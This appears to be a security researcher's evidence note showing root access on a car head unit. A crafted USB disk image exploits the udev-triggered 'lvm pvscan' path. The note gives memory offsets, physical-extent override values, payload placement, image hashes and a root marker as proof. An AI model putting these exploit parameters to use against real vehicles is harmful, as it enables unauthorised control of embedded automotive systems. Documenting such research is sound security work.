# usblvm2 on real car (300.12) - root evidence

Date: 2026-12-26/27
Target: real car head unit, kernel `Linux infoz 5.4.302-INFOZ #1 SMP PREEMPT Tue Jan 1 00:00:00 UTC 1980 x86_64 GNU/Linux`
Trigger: udev rule `/usr/lib/udev/rules.d/69-dm-lvm.rules:87` -> `/usr/sbin/lvm pvscan --cache --listvg --checkcomplete --vgonline --autoactivation event --udevoutput --journal=output /dev/sda`

## Winning candidate: B_66030

- archive/backup layout variant B: `cmd->archive_params = cmd+0x7d88`, `cmd->backup_params = cmd+0x7da8`
- filter offset variant: `cmd->filter = cmd+0x66030` (udev env count 32/33; car kernel 5.4 has no `DISKSEQ`, so 32 vars)
- final PE overrides (from base e300/lab image):
  - pe49 = 0x65e07
  - pe55 = 0xffee4f4
  - pe59 = 0xffb6204
  - pe61 = 0xfe36c71
- v3 payload in sector 0
- blob 10752 bytes (21 sectors), blob sha256 `9712955f44fdc3654e8acbde9df0139411dcf7fa8977a795d0870487e56c18aa`
- full 128 MiB raw image sha256 `5246e502c856f0030ef4428f268742274c29f34bf61a210dfe3797ebf6054a4c` (gz sha256 `b33e271ff2a59a8d7fd117c86a79299f04d14c22f6e9267f1801bace75548994`, stored as B_66030_v3.img.gz)
- auto-cycling firmware candidate index 0; found on first candidate.

## Gadget evidence

```json
{"img":"B_66030","cand":0,"total":44,"next":0,"found":true,"auto":true,"reads":90,"writes":1,"read_sector0":true,"read_label":true,"read_mda":true,"read_other":true,"startstop":false,"marker":true,"first_read_lba":0,"marker_len":512}
```

Marker at LBA 131072, 512 bytes:

```text
MARKER-7f3a9
uid=0(root) gid=0(root)
Linux infoz 5.4.302-INFOZ #1 SMP PREEMPT Tue Jan 1 00:00:00 UTC 1980 x86_64 GNU/Linux
```

`/marker` ascii confirms `uid=0(root) gid=0(root)` on the car kernel.
